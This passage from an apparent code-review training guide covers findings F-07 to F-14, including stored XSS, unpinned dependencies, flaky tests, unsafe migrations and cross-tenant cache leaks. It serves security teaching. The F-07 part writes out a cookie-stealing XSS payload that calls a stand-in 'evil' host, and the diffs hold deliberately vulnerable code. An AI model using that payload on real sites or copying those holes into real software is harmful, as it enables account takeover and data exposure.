Why:   The | safe filter bypasses autoescaping with no sanitizer
       in the pipeline: comment.body is rendered as raw HTML on
       every viewer's page. A stored payload such as
       <img src=x onerror=fetch('//evil/?'+document.cookie)>
       runs in the session of everyone who reads the comment --
       account takeover, not defacement. Comment authors include
       any registered user, so this is a public stored-XSS vector.
Fix:   Render markdown through a sanitizer with an allowlist
       (server-side, before the template): paragraphs, emphasis,
       links with http(s) only, images via proxy -- everything
       else escaped. Add a test posting the payload above and
       asserting it renders escaped. Sweep other | safe uses in
       the same PR while you are here.
```

**Why this severity.**

BLOCK on every assignment test, with room to spare.

- Merge test: the vulnerability is live at merge on a page any registered user can write to; no flag or rollout gates it.
- Signature test: stored XSS leading to session theft is the canonical finding you do not accept in writing; it is also the one audits and bug bounties find first.
- Action test: code and pipeline must change; the fix has a standard shape, so the direction is concrete.

Why not WARN: there is no bounded version of "users can inject HTML for now". WARN is for risks with an owner and a window; this is an unbounded exposure on a public surface.

Why not NOTE: no.

**What a good author reply looks like.**

```text
Author, replying to F-07:

"Right, | safe was a shortcut around not having a renderer.
2d1c77e: comments are rendered server-side with markdown-it
plus an allowlist sanitizer (DOMPurify server config: p, em,
strong, a[href^=http], img proxied through /media); output is
escaped HTML stored on the comment, so the template drops | safe
entirely. Tests: the img-onerror payload renders as text; a
javascript: link is dropped; nested bold renders. Swept the
repo: two more | safe uses, both in email templates with
admin-only content -- flagged in F-07b discussion, same fix
queued."
```

What makes it good: it removes the bypass rather than adding a guard in front of it, chooses allowlist over blocklist, tests the actual payload class, and sweeps the pattern across the repo -- one finding, the whole defect family.

**If the author pushes back.**

- "Authors are semi-trusted." One compromised or malicious account injects script into every viewer's session; "semi-trusted" writers are precisely the threat model for stored XSS. Trusted-writer-only content belongs behind a different permission, not behind an unsafe filter.
- "CSP will catch it." CSP is defense in depth with real gaps (inline handlers, no CSP on legacy views, report-only rollouts). Escape and sanitize first; CSP second.
- "We need formatting." Sanitization provides formatting -- bold, links, lists -- and denies scripts. That is exactly the tradeoff the allowlist encodes. `| safe` provides scripts too, which is the problem.

**Edge cases.**

- Allowlist review is part of the fix: attribute-based vectors (`style`, `srcset`, `formaction`) and `javascript:` URLs pass naive blocklists.
- Markdown link parsing: `[click](javascript:alert(1))` looks like text; the renderer must validate schemes, not the template.
- Email templates: HTML email is a different rendering engine with weaker escaping guarantees; the same content needs the same sanitizer, applied where the HTML is produced.
- Client-side rendering (React `dangerouslySetInnerHTML`, Vue `v-html`): identical finding with identical fix; the sanitizer runs before the property is set.
- Existing data: stored bodies may already contain payloads; sanitize at render time (or re-render stored content) rather than trusting old rows because they predate the feature.

## 10. F-08 New dependency without a version pin

**Scenario.** PR #690, "Parse recurring schedule strings", on the scheduling service. The author adds a small utility need and pulls in a well-known parsing library. The application's other requirements all carry pins or lockfiles; the new line does not. The image build resolves the newest version at build time, so two builds of the same commit can run different code, and the diff itself does not record which version the author actually tested against.

**The diff.**

```diff
--- a/requirements.txt
+++ b/requirements.txt
@@ -3,6 +3,7 @@
 fastapi==0.110.*
 uvicorn==0.29.*
 pydantic==2.*
+python-dateutil
 redis==5.*
```

**The finding.**

```text
[F-08] WARN (R-REV-28)
Where: requirements.txt:6 - new dependency python-dateutil
Why:   The new dependency has no pin while every other line does,
       so builds are non-reproducible for this path: the next
       image build may run a different version than the one this
       PR tested, and a compromised or broken upstream release is
       picked up silently. There is also no record of the license
       or the advisory scan for the resolved version. The pinning
       convention is already established three lines up; this
       line breaks it.
Fix:   Pin what you tested (python-dateutil==2.9.0), commit the
       resolved lockfile for the whole app so transitive
       dependencies are pinned too, and run the license/advisory
       scan the repo's convention requires. If upgrades are
       wanted, let the bump come through tooling with a review --
       not through the next rebuild.
```

**Why this severity.**

WARN because the risk is real, but bounded today and cheap to close.

- Merge test: a defect does not ship at merge -- the resolved version is almost certainly fine, and the failure mode is probabilistic and deferred to the next build. That is a risk with an owner, not a live defect.
- Signature test: "we do not know which versions are in production" is not a sentence you want to say after an incident. The lockfile requirement is standard enough that accepting its absence needs a written disposition.
- Action test: there is a concrete fix (pin + lock), so NOTE is wrong.

Why not BLOCK: nothing in the diff is known-broken, and the team's other pins show the convention exists and is enforceable in a follow-up commit. If the repo had no lockfile at all and rebuilt images from HEAD on a schedule, the same finding escalates -- the exposure compounds with deploy frequency.

**What a good author reply looks like.**

```text
Author, replying to F-08:

"Missed the convention, thanks. 0d3cc41: pinned to
python-dateutil==2.9.0 (the version I tested against), added
requirements.lock via pip-compile for the full app, and ran
the scan -- license MIT-family, no open advisories. Added a CI
step that fails the build when requirements.txt changes without
a lockfile change, so the next person gets the reminder I
didn't. Upgrade path: dependabot bumps the lock with a PR, as
we already do for the frontend."
```

What makes it good: it restores the convention, closes the transitive hole with a lockfile rather than only the direct pin, adds a CI guard so the class is enforced, and names the upgrade mechanism -- which answers the "but we want updates" argument before it is made.

**If the author pushes back.**

- "Ranges get security patches automatically." They also get breaking changes and supply-chain surprises, silently, on someone else's schedule. Pinning plus automated bump PRs gets patches with review; ranges get patches with hope.
- "It is a tiny, stable library." The risk is not only the library: it is the transitive set it resolves to, and the reproducibility of your own builds. Smallness of the direct dependency does not bound the resolved tree.
- "Lockfile tooling is overkill for one dep." The lockfile pins everything already installed; it is one command here. If the team genuinely rejects lockfiles, that is a repo-wide convention decision to make once in writing -- not per-PR.

**Edge cases.**

- Libraries (published packages) versus applications: libraries conventionally declare compatible ranges and let the app pin; applications pin exactly and lock. Say which this repo is; the answer changes the fix.
- Internal forks and private mirrors: pin to the mirrored version and record the source, so a deleted upstream tag cannot break builds.
- Yanked releases: ranges can resolve to a yanked version during builds; locks cannot retroactively change what was tested.
- Already-using-a-lockfile repos: the finding shrinks to "the new line bypassed the lock workflow"; the fix is running the lock tool, and severity may drop to NOTE with the Nit framing once fixed.
- Vendor bundles copied into the tree (a vendored `dateutil/` directory): now the pin question becomes a code-review question -- record the vendored version and the update procedure in the vendored copy's README.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 6 (security rules; dependency and supply-chain checks) and section 11 (decision rules; what the disposition records).
- `../laws/review-laws.md` Law 14 (security outranks style -- even when the violation looks like formatting) and Law 10 (the approval record covers the dependency you shipped).
- `../faq/review-faq.md` Q-33 -- reviewing dependencies in five minutes.

## 11. F-09 Sleep-based async test

**Scenario.** PR #744, "Cover the webhook retry loop", on the notification service. The author adds a test for a real bug fix (retries were not happening) and, because the retry loop has backoff, uses sleeps to "give it time". The test passes locally and asserts the right thing, but its correctness depends on scheduler timing: on a loaded CI runner, 500 ms can be too short or -- worse -- the two sleeps can interleave with the backoff schedule so the assertion passes for the wrong reason or fails intermittently. The test also adds 1 second of wall time to the suite.

**The diff.**

```diff
--- a/src/notify/__tests__/retry.test.ts
+++ b/src/notify/__tests__/retry.test.ts
@@ -12,8 +12,17 @@ it("retries a failed webhook three times", async () => {
   server.use(failingHandler({ failTimes: 2 }));
   const promise = deliver("https://hooks.test/eg");
+  // give the retrier time to run its backoff loop
+  await new Promise((r) => setTimeout(r, 500));
   server.use(okHandler());
+  await new Promise((r) => setTimeout(r, 500));
   const result = await promise;
   expect(result.attempts).toBe(3);
 });
```

**The finding.**

```text
[F-09] WARN (R-REV-46)
Where: src/notify/__tests__/retry.test.ts:16 - retry test
Why:   The test's correctness depends on wall-clock timing: the
       sleeps guess when the backoff loop fires, so on a loaded
       runner the first 500 ms can end mid-backoff (handler
       swapped too early -- the test passes without proving a
       retry happened) or the assert can race the loop (intermittent
       failure). Timing guesses in tests fail in both directions:
       they are flaky when slow and meaningless when lucky. The
       suite also gains 1 s per run.
Fix:   Await observables, not durations: poll on the exposed
       state (attempts count / delivery promise) with a timeout
       using the test framework's waitFor, or drive the backoff
       with fake timers (advanceTimersByTime) so the schedule is
       deterministic. Keep one focused real-timer test for the
       backoff window itself.
```

**Why this severity.**

WARN because the test asserts the right behavior and usually passes; the defect is reliability and meaning, not coverage.

- Merge test: a real regression test ships, so the change's claim is covered; the flaw is that the test can fail on good code and pass on bad code near the timing boundary. That is a defect in the test, which ships with the PR -- bounded, fixable, and intermittently visible, hence WARN.
- Signature test: a test that fails randomly trains the team to re-run until green; that habit is the known mechanism by which real regressions get waved through. Nobody defends a known-flaky test in writing.
- Action test: there is a standard fix (waitFor or fake timers), so NOTE is wrong.

Why not BLOCK: the test does cover the behavior most of the time, and the fix is contained to the test file. If this pattern were load-bearing for the only regression coverage of the bug fix (F-04-style), or if CI were already red-intermittent, it escalates -- a flaky suite is a BLOCK on the team's ability to review at all (Law 12).

**What a good author reply looks like.**

```text
Author, replying to F-09:

"Agreed, sleeps were a shortcut. c81b7f2: deliver() now
resolves with the final result and retries are observable via
onAttempt callback already exposed for metrics; the test uses
waitFor(() => attempts.length === 2) then swaps the handler,
with a 5 s timeout instead of guessed durations. Backoff
schedule itself gets one dedicated test with fake timers
(advanceTimersByTime(2000) -> exactly 3 attempts, gaps
asserted). Suite time for this file: 1.4 s -> 180 ms. No
production code change needed."
```

What makes it good: it moves the assertion from "enough time passed" to "two attempts happened", keeps exactly one real-timer test for the one thing real timers can prove (the window), and reports the runtime win -- which is how the author shows the fix did not cost realism.

**If the author pushes back.**

- "It passes locally and on CI." Today, at current load. The failure rate is a function of runner contention you do not control; the finding is about the test's meaning, not its current pass rate.
- "Fake timers hide real timing bugs." They hide wall-clock accidents, not bugs. The backoff schedule is asserted separately against the schedule's contract; production timing failures show up in metrics, not in unit tests.
- "waitFor polls, that is also a sleep." Polling on an observable state with a timeout is fundamentally different: it succeeds as soon as the fact is true and fails with a diagnostic when it is not, regardless of machine speed.

**Edge cases.**

- Real backoff windows: one focused test with real timers is legitimate when the window itself is the contract; assert gaps, not sleeps.
- Debounce/throttle logic: fake timers plus `advanceTimersByTime` is the standard; assert call counts after each advance.
- Integration tests against real queues: replace sleeps with awaiting the queue's delivery receipt or an observable fixture state; where nothing is observable, poll with a generous timeout and a clear failure message.
- Retry storms in tests: a test that fires deliver() without awaiting can leak timers into other tests; ensure the promise and its timers settle (or are cancelled) per test.
- Language runtime differences: Python's `time.sleep` in async tests blocks the loop, which hides different bugs; the finding's shape is identical across languages.

## 12. F-10 Migration without a rollback path

**Scenario.** PR #701, "Add org slugs for prettier URLs", on the multi-tenant platform. The migration adds a nullable column, backfills it from `name`, enforces NOT NULL, and creates a unique index. The `downgrade` function is `pass`. The author's description says "rollback is a drop, we can add it later". Two things are hiding in that sentence: the backfill can fail mid-migration on duplicate names, and the release runbook's rollback step will silently do nothing while reporting success.

**The diff.**

```diff
--- /dev/null
+++ b/db/migrations/0042_add_org_slug.py
@@ -0,0 +1,18 @@
+def upgrade(conn):
+    conn.execute("ALTER TABLE orgs ADD COLUMN slug text")
+    conn.execute(
+        "UPDATE orgs SET slug = lower(name) WHERE slug IS NULL"
+    )
+    conn.execute(
+        "ALTER TABLE orgs ALTER COLUMN slug SET NOT NULL"
+    )
+    conn.execute(
+        "CREATE UNIQUE INDEX idx_orgs_slug ON orgs (slug)"
+    )
+
+
+def downgrade(conn):
+    pass
```

**The finding.**

```text
[F-10] WARN (R-REV-20)
Where: db/migrations/0042_add_org_slug.py:16 - downgrade()
Why:   The upgrade is four steps including a backfill whose
       collisions (two orgs named alike) fail the unique index
       mid-migration, and the downgrade is a no-op that reports
       success. The release runbook's rollback step therefore
       does nothing while claiming to roll back: the next
       incident during this migration window has no verified
       escape path. "We can add it later" is a promise the
       runbook cannot keep at 3 a.m.
Fix:   Implement downgrade (drop index, drop column) so the
       documented rollback is real, and de-risk the backfill:
       resolve collisions explicitly (append -2, -3) or fail
       fast with a report before the constraint lands. If the
       team decides this is a one-way migration, record that in
       the runbook and delete the empty downgrade so the tool
       fails loudly instead of pretending.
```

**Why this severity.**

WARN because the risk is operational and conditional -- it requires the deploy to go wrong to matter.

- Merge test: merged as-is, production behavior is correct; the defect is that a documented procedure (rollback) has become a lie. That is a real, recordable risk -- the disposition decides whether it is fixed or formally accepted.
- Signature test: "our rollback path was a no-op during the incident" is a classic postmortem line. The signature test asks whether you would accept that in writing; most teams would not, which is why this lands WARN with a required disposition rather than NOTE.
- Action test: the fix is a dozen lines of SQL and one runbook sentence, so NOTE is wrong.

Why not BLOCK: the upgrade itself is reasonable and backward-compatible for old code (an extra column does not confuse it); nothing forces an immediate failure. If the migration were destructive (DROP COLUMN with data loss) and the downgrade empty, the same finding is BLOCK -- the forward path would destroy the only copy of the data.

**What a good author reply looks like.**

```text
Author, replying to F-10:

"Fair on both halves. 58e07c3: downgrade drops the index and
the column, and I rehearsed it on the staging copy (verified
row counts and that the pre-0042 app image boots against the
rolled-back schema). For collisions: backfill now resolves
duplicates deterministically (name, then -2/-3 suffix by id
order) and logs each resolved pair for the audit trail. The
'one-way migration' option is now documented in the runbook as
explicitly not our choice for this one."
```

What makes it good: it does the fix and the rehearsal -- the downgrade that has never run is also a lie, just a slower one -- and it answers the collision risk with a deterministic rule plus a log, which is the audit-friendly shape.

**If the author pushes back.**

- "Nobody rolls back schema; we fix forward." Then say so in the runbook and make the tooling honest (delete the empty downgrade so the framework errors on rollback). A fix-forward policy stated in advance is a decision; a silently empty downgrade is a gap wearing a decision's clothes.
- "The backfill cannot collide; names are unique." Are they unique case-insensitively, across deleted orgs, across the `lower()` transformation (two names can lower to the same string)? Show the query that proves it; the collision clause in the fix costs one UPDATE tweak.
- "Downgrade drops data, it is dangerous." Dropping a derived column destroys nothing that is not recomputed from `name`; danger would be real if the column held user data. Say what the downgrade destroys in the runbook either way.

**Edge cases.**

- Expand-contract migrations: additive steps (add nullable column, dual-write, backfill, switch reads, drop old) each get their own reversible step; the empty-downgrade problem usually signals the steps were merged too early.
- Giant backfills: a single UPDATE over millions of rows holds locks and replication lag; batch by ID range and let the migration be resumable.
- Index builds on hot tables: `CREATE INDEX CONCURRENTLY` (Postgres) avoids write-blocking; the migration framework's transaction wrapping needs to allow it.
- Foreign keys added later: a rollback order (drop constraints before columns) must be explicit; the tool will not infer it.
- Roll-forward rehearsals: the cheapest verification of any migration is running it against a production-shaped copy and timing it; the second cheapest is reading the runbook's rollback section and noticing it is empty.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 5 (correctness and deploy-safety checks) and section 11 (what the merge record captures).
- `../laws/review-laws.md` Law 10 (approval is a contract -- including with the runbook) and Law 8 (untested claims: a downgrade that has never run is an untested claim).
- `../faq/review-faq.md` Q-15 -- reviewing schema changes; Q-70 -- what belongs in the merge record.

## 13. F-11 Feature flag default-on for a destructive action

**Scenario.** PR #738, "Automated draft cleanup", on a document platform. A nightly cron deletes drafts untouched for 180 days. The author wraps it in a feature flag "so we can turn it off quickly" and sets the flag default to true, because "otherwise the flag does nothing". The code comment in the replaced marker says "ship after legal review", and no gate in the diff references that review. The deletion is a hard `DELETE`, not a soft delete.

**The diff.**

```diff
--- a/src/jobs/cleanup.py
+++ b/src/jobs/cleanup.py
@@ -9,6 +9,17 @@ def register(app):
     @app.cron("0 3 * * *")
     def purge_drafts():
-        pass  # unfinished: ship after legal review
+        enabled = flags.get("purge_drafts_enabled", default=True)
+        if not enabled:
+            return
+        cutoff = utcnow() - timedelta(days=180)
+        rows = db.execute(
+            "DELETE FROM drafts "
+            "WHERE updated_at < %s AND status = 'draft'",
+            (cutoff,),
+        )
+        audit.log("drafts.purged", count=rows.rowcount)
```

**The finding.**

```text
[F-11] BLOCK (R-REV-08)
Where: src/jobs/cleanup.py:12 - purge_drafts()
Why:   The flag defaults to true, so merge is release: the first
       nightly run after this deploys hard-DELETEs every draft
       older than 180 days in production, before the legal review
       the replaced marker calls for and before anyone has seen the
       deletion counts. The flag as written is a kill switch for
       behavior that has already started, not a gate that decides
       whether it starts.
Fix:   Default the flag to false and enable it deliberately per
       environment by an owner after legal signs off. Before the
       first real run, add a dry-run mode that logs the would-be
       count and oldest/newest affected rows, and prefer a
       soft-delete (retention status) so the first runs are
       reversible. The runbook note "what to do if a purge was
       wrong" belongs in the same PR.
```

**Why this severity.**

BLOCK because the merge itself starts irreversible data destruction on a schedule.

- Merge test: merged as-is, the defect is live at 03:00 the next night -- rows are gone with no soft-delete to recover them. No further deploy, config change, or human action is required for the destruction to begin.
- Signature test: "we deleted user documents before legal review because the flag defaulted on" is not a sentence that survives a postmortem. The signature test is unambiguous here.
- Action test: the author must change the default and add the staging steps; nothing in discussion makes the first run safer.

Why not WARN: WARN accepts bounded risks in writing. This risk is not bounded -- the blast radius is every old draft in every tenant, and the action is irreversible. The difference between a kill switch (default on, flag disables) and a rollout gate (default off, flag enables) is exactly the difference between WARN and BLOCK here.

Why not NOTE: notes do not delete data.

**What a good author reply looks like.**

```text
Author, replying to F-11:

"You're right, I conflated kill switch with gate. 77c90e2:
default is now False; enabling is a per-env flag change owned
by @product-ops after legal signs off (ticket LEGAL-77 linked).
Before the first real run: dry_run mode logs the affected
count plus min/max updated_at and one sampled document id per
org, and we review that output in the ops channel. The delete
is now a soft delete (purged_at set, excluded from queries)
with a 30-day grace before a second job hard-deletes -- so the
first month of the feature is fully reversible. Runbook added:
restore procedure and the flag name to flip at 3 a.m."
```

What makes it good: it separates the three decisions that the original diff fused -- whether the behavior exists (merge), whether it runs (flag, owned), and whether it is reversible (soft delete) -- and each gets an owner and an artifact. The runbook note closes the loop at 3 a.m., not in the thread.

**If the author pushes back.**

- "The flag exists so we can turn it off quickly." A kill switch requires noticing the problem first; with hard DELETE, the evidence is gone when you notice. That argument supports a gate plus soft delete, which is the fix -- not the original default.
- "Legal review will happen before tonight." Then encode it: the flag flip is owned by the person who can say legal signed off. Hope that a review happens before a cron fires is not a gate; it is a schedule.
- "180 days is obviously safe." Obviously safe is a claim the dry-run can verify in one line, and the sampling shows whose documents are actually in scope. Ship the claim with the evidence.

**Edge cases.**

- Environment-specific defaults: a flag that is false in staging and true in production is still a gate, but the default in code must be the safe one -- config drift is how "just this environment" becomes every environment.
- Request-time destructive actions (bulk delete endpoints) have the same shape; the flag gates the endpoint, and the default-on version is equally BLOCK.
- Retention policy as the real fix: if deletion is a compliance requirement, the policy object (who, when, exceptions) belongs in config with its own audit trail -- the cron should execute policy, not encode it.
- Multi-tenant blast radius: a per-org rollout (flag per org) shrinks the first mistake from every tenant to one; the audit log already records orgs, so the sampling is cheap.
- Clock skew and timezones for "180 days": the cutoff derives from UTC here, which is consistent with F-06's lesson -- one clock, stored boundaries.

## 14. F-12 Error message leaking internals

**Scenario.** PR #612, "Make 500s actionable for support", on a public-facing API. Support engineers currently cannot tell what broke when a user pastes an opaque error. The author adds the exception text, stack trace, and the failing driver query to the JSON error body. The intent is good; the mechanism publishes server internals to every client that can trigger a 500 -- which, on a public endpoint, is every attacker with a fuzzer.

**The diff.**

```diff
--- a/src/api/errors.py
+++ b/src/api/errors.py
@@ -18,6 +18,15 @@ def install_error_handlers(app):
     @app.exception_handler(Exception)
     async def unhandled(e: Exception):
         logger.exception("unhandled error")
-        return JSONResponse(status_code=500,
-                            content={"error": "internal_error"})
+        return JSONResponse(status_code=500, content={
+            "error": "internal_error",
+            "detail": str(e),
+            "stack": traceback.format_tb(e.__traceback__),
+            "query": getattr(getattr(e, "orig", None), "query", None),
+        })
```

**The finding.**

```text
[F-12] WARN (R-REV-26)
Where: src/api/errors.py:21 - unhandled()
Why:   The 500 body now returns exception text, stack frames, and
       the failing SQL to any client. That discloses file paths,
       driver internals, table and column names, and sometimes
       data fragments (a str(e) on an integrity error quotes the
       offending values). It hands attackers a map of the stack
       and lets them fingerprint framework and query shapes, and
       it can leak user data into responses, logs on the client
       side, and screenshots in support tickets. The support goal
       is real; the body is the wrong channel.
Fix:   Return a request_id (already in logs) in the body and keep
       detail/stack/query server-side, correlated by that id.
       Support tickets then carry an id support can look up. If
       richer detail is needed for first-party debugging, gate it
       behind an authenticated debug header that is disabled in
       production by default.
```

**Why this severity.**

WARN because the disclosure aids attacks and leaks data but does not itself bypass authorization.

- Merge test: strictly, a defect ships -- public responses disclose internals. But the exploit path is reconnaissance (fingerprinting, schema guessing) plus incidental data exposure, not direct compromise; teams reasonably calibrate this as WARN with a required disposition rather than BLOCK.
- Signature test: "our 500 bodies contain stack traces and SQL" is not a sentence you accept silently; if this merged silently, the next security review would reopen it. The disposition (fixed or accepted with justification) is mandatory -- which is WARN semantics, not NOTE.
- Action test: the fix is small and concrete, so NOTE is wrong.

Why not BLOCK for most teams: no privilege boundary is crossed by the disclosure itself, and the fix is one handler. It becomes BLOCK when the surface is unauthenticated and internet-facing at scale, when `str(e)` routinely contains user data under a compliance regime, or when the team's standard (R-REV-26's MUST form) names error bodies as a hard boundary -- say which applies in the Why field, because the calibration is the point of this entry.

**What a good author reply looks like.**

```text
Author, replying to F-12:

"Agreed on the channel, the goal stands. 9be1d05: 500 bodies
now return {error: internal_error, request_id} where request_id
is the same id logged by logger.exception; support dashboard
gets an id lookup view (support sees detail/stack there, with
their existing RBAC). Added a test that a forced 500 response
contains no 'detail', 'stack', or 'query' keys, and a lint-ish
test scanning error paths for str(e) in bodies. Docs updated:
the support playbook says 'ask for the request_id'."
```

What makes it good: it keeps the support win by moving detail to where RBAC already exists, and the two tests pin the boundary so the next well-meaning PR cannot quietly re-add `str(e)`.

**If the author pushes back.**

- "Support needs the details." Support does -- through the request id, from the log store they already have access to. The response body reaches users and attackers; the log store reaches staff. The finding moves the detail one channel over, it does not remove it.
- "Attackers already know we use Postgres." Fingerprinting is cumulative: paths, query text, and framework strings turn "probably Flask" into a build inventory. Cost to remove is one line; there is no offsetting benefit to keeping it.
- "Only our mobile app calls this." Mobile clients screenshot errors into tickets and stores, run on devices users do not control, and the endpoint is reachable by anyone who can read the app. "First-party client" is not a boundary on a public endpoint.

**Edge cases.**

- Internal admin tools: lower exposure, but screenshots and browser extensions still carry bodies around; the request-id pattern costs nothing and works everywhere, so most teams keep it even internally.
- Structured exceptions with data: integrity errors quote row values; that is user data leaving the system under a compliance lens -- check what your framework puts in `str(e)` before trusting it.
- Client-side error reporting (Sentry-style): the same rule holds -- report the request id and let the server's own breadcrumbs carry the detail; scrub stack frames of secrets before upload.
- Rate limiting and fuzzing: error bodies are how fuzzer output gets interesting; measure the delta by diffing a fuzz run before and after the fix if you need to convince a stakeholder.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 6 (security; disclosure and logging checks) and section 2 (why a WARN still needs a disposition).
- `../laws/review-laws.md` Law 14 (security outranks style) and Law 5 (questions beat verdicts -- the support need was legitimate; the thread should solve it, not scold it).
- `../faq/review-faq.md` Q-32 -- what makes an error message a leak; Q-34 -- when to escalate outside the thread.

## 15. F-13 Accessibility regression missing label

**Scenario.** PR #477, "Redesign API key settings form", on the developer console. The redesign moves inputs into a new "compact field" style. The visible `<label>` element is dropped and the placeholder text now carries the field's name. Visually the form looks the same or better. For a screen reader user, the input now announces as "edit text" with no name; for a sighted user with low vision or anyone who has typed, the placeholder disappears and nothing explains the field. This is a regression from the previous markup, which had a proper label.

**The diff.**

```diff
--- a/src/web/settings/ApiKeyForm.tsx
+++ b/src/web/settings/ApiKeyForm.tsx
@@ -30,11 +30,14 @@ export function ApiKeyForm() {
   return (
     <form onSubmit={submit}>
-      <div className="field">
-        <label htmlFor="key-name">Key name</label>
-        <input id="key-name" value={name} onChange={(e) => setName(e.target.value)} />
-      </div>
+      <div className="field compact">
+        <input
+          className="key-input"
+          value={name}
+          onChange={(e) => setName(e.target.value)}
+          placeholder="Key name"
+        />
+      </div>
```

**The finding.**

```text
[F-13] BLOCK (R-REV-40)
Where: src/web/settings/ApiKeyForm.tsx:33 - ApiKeyForm()
Why:   The redesign replaces the programmatic label with a
       placeholder: the input has no accessible name, so screen
       readers announce an unnamed "edit text", and the only
       visible hint vanishes on first keystroke. This regresses
       from the previous markup, fails WCAG 1.3.1 / 3.3.2 /
       4.1.2, and breaks form autofill heuristics that read
       labels. Every field touched by the new "compact" style
       has the same defect, not just this one.
Fix:   Restore a real label per field -- visually hidden
       (sr-only) if the compact design wants minimal chrome --
       and keep the placeholder as an example value ("Monthly
       reporting key"). Run the keyboard-only pass and one
       screen-reader smoke test over the redesigned form; add
       the axe rule check to the component tests so the style
       variant cannot ship unlabeled fields again.
```

**Why this severity.**

BLOCK because the catalog's own example of a BLOCK is a new control that cannot be reached or named, and this is that.

- Merge test: merged as-is, the form ships unusable to screen reader users and degraded for autofill and low-vision users. The defect is live for real users on day one; there is no partial version of a form that is nameable.
- Signature test: a WCAG-failing form on a public console is an audit finding and, for many teams, a legal exposure. Nobody accepts that silently.
- Action test: the fix is a few lines per field plus one automated guard, so NOTE is wrong.

Why not WARN: WARN would fit a de-emphasized element just below contrast threshold, where the author can argue usage data and accept explicitly. A control with no name is not a marginal case; it is the control failing to exist for a whole class of users.

**What a good author reply looks like.**

```text
Author, replying to F-13:

"Missed that the compact style spec said 'placeholder only' --
that spec line was wrong, fixing it too. 3f0d21a: every
compact field renders a sr-only label tied with htmlFor
(visible labels stay where they exist), placeholders now
carry example values. Keyboard-only pass done on the form
(tab order, no traps, Enter submits), VoiceOver smoke test
recorded in the PR description. axe checks added to the
component tests: label rule on all inputs; CI red if the
compact style ever renders one unlabeled. Design ticket
DES-231 updates the style guide wording."
```

What makes it good: it fixes the markup, fixes the source of the mistake (the style spec), and adds the automated guard that makes the regression class CI-detectable. The recorded smoke test in the PR description is the evidence the next reviewer verifies instead of re-deriving.

**If the author pushes back.**

- "The placeholder says what it is." Placeholders disappear on input, are skipped by some assistive tech announcements, render below contrast minimums in most designs, and are not the control's accessible name. Every one of those is a different user hitting the same wall.
- "We will add aria-label later." Later is after merge; the cost is the same two lines now. If the design genuinely cannot fit a label this sprint, the sr-only label keeps semantics with zero visual change -- there is no design tradeoff to defer.
- "Our users do not use screen readers." You do not know that; autofill, voice control (which reads accessible names), and low-vision users all consume the same semantics. The finding is not about a niche; it is about the control having a name.

**Edge cases.**

- Icon-only buttons: the same defect shape -- an accessible name (`aria-label` or visually hidden text) is mandatory; "the icon is obvious" is not a name.
- `aria-label` versus `aria-labelledby`: prefer a real label element tied with `htmlFor`; reach for ARIA only when markup cannot carry it.
- Grouped inputs (radio sets, address blocks): groups need `fieldset`/`legend` or group labelling; individual labels are necessary but not sufficient.
- Placeholders as examples: legitimate once a label exists; the placeholder should never be the only instruction (validation hints belong in help text and error messages).
- Automated checks: axe catches missing names but not bad names ("input 1"); the manual screen-reader smoke test is the complement, not a substitute.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 8 (accessibility rules; names, roles, keyboard).
- `../laws/review-laws.md` Law 3 (design before syntax -- the style spec was the design defect) and Law 11 (labeled findings: the a11y nit below is the model).
- `examples/design-review-scenarios-part-01.md` -- form and input states from the user's side.
- `../faq/review-faq.md` Q-44 -- catching a missing label in a diff.

## 16. F-14 Cache key missing the tenant ID

**Scenario.** PR #694, "Speed up the reports summary page", on a multi-tenant analytics product. The summary computation is expensive (aggregates over the last 30 days), so the author adds a 5-minute cache in front of it. The cache key includes the requested date range but not the organization that requested it. First request for tenant A populates the key; every other tenant asking for the same range gets A's numbers for up to five minutes. Because the values are plausible-shaped reports, the wrongness is quiet, intermittent, and maddening to reproduce.

**The diff.**

```diff
--- a/src/reports/summary.py
+++ b/src/reports/summary.py
@@ -40,6 +40,16 @@ def summary_view(request):
-    rows = compute_summary(request.org)
-    return render(request, "summary.html", {"rows": rows})
+    cache = get_cache("reports")
+    rng = request.query_params.get("range", "30d")
+    key = f"summary:v3:{rng}"
+    hit = cache.get(key)
+    if hit is None:
+        hit = compute_summary(request.org)
+        cache.set(key, hit, ttl=300)
+    rows = hit
+    return render(request, "summary.html", {"rows": rows})
```

**The finding.**

```text
[F-14] BLOCK (R-REV-24)
Where: src/reports/summary.py:44 - summary_view()
Why:   The cache key omits the tenant: the first org to request
       a range populates summary:v3:<range>, and every other org
       gets that org's summary for up to 300 s. Cross-tenant
       data exposure, intermittent by cache timing, and
       un-reproducible by support because the cache hides the
       evidence. The range value also flows from the query
       string into the key unvalidated, so arbitrary strings
       forge arbitrary keys (cache-key injection, colon
       collisions included).
Fix:   Put the tenant in the key (summary:v3:org:<id>:<range>),
       validate range against an allowlist before it touches the
       key, and add a test that two orgs requesting the same
       range get different payloads. If per-user scoping exists
       inside a tenant, the user (or role) belongs in the key
       too -- see edge cases.
```

**Why this severity.**

BLOCK because it is a live cross-tenant read.

- Merge test: merged as-is, wrong-tenant data is served the moment two tenants hit the same range within five minutes of each other. On a reports page that is roughly the definition of normal usage.
- Signature test: tenant A seeing tenant B's numbers is the finding that ends up in customer contracts and incident reports. There is no written acceptance of it.
- Action test: code must change; the fix is two lines (key + allowlist) plus one test, so discussion adds nothing.

Why not WARN: WARN fits a performance risk accepted with a disposition. This is not a performance defect at all -- the cache works; it works for the wrong tenant. Authorization defects do not soften because the mechanism is a cache instead of a query.

Why not NOTE: no.

**What a good author reply looks like.**

```text
Author, replying to F-14:

"Embarrassing and clear-cut, thanks for catching it. d4410aa:
key is now f"summary:v3:org:{request.org.id}:{rng}", range is
validated against {7d, 30d, 90d, custom_start_end} before it
reaches the key, and custom_start_end values are parsed into
canonical dates so equivalent queries share one key. Tests:
two orgs assert different payloads for the same range; a
range of "../../etc" is a 400; cache hits are asserted via a
stub cache. Also moved ttl=300 to settings as
REPORTS_SUMMARY_TTL since ops asked for that knob anyway."
```

What makes it good: it fixes the isolation hole and the injection hole in one commit, canonicalizes the range so the fix does not quietly destroy the cache-hit rate it was built for, and pins both behaviors with tests.

**If the author pushes back.**

- "The cache is namespaced by prefix." The prefix is shared across tenants; namespacing by feature is not namespacing by tenant. Show, don't tell: the two-org test demonstrates it in one run.
- "Five minutes is short." Five minutes, five times an hour, every hour -- and the wrongness lands in exported PDFs and screenshots that persist long after the TTL expires. TTL bounds the window, not the harm.
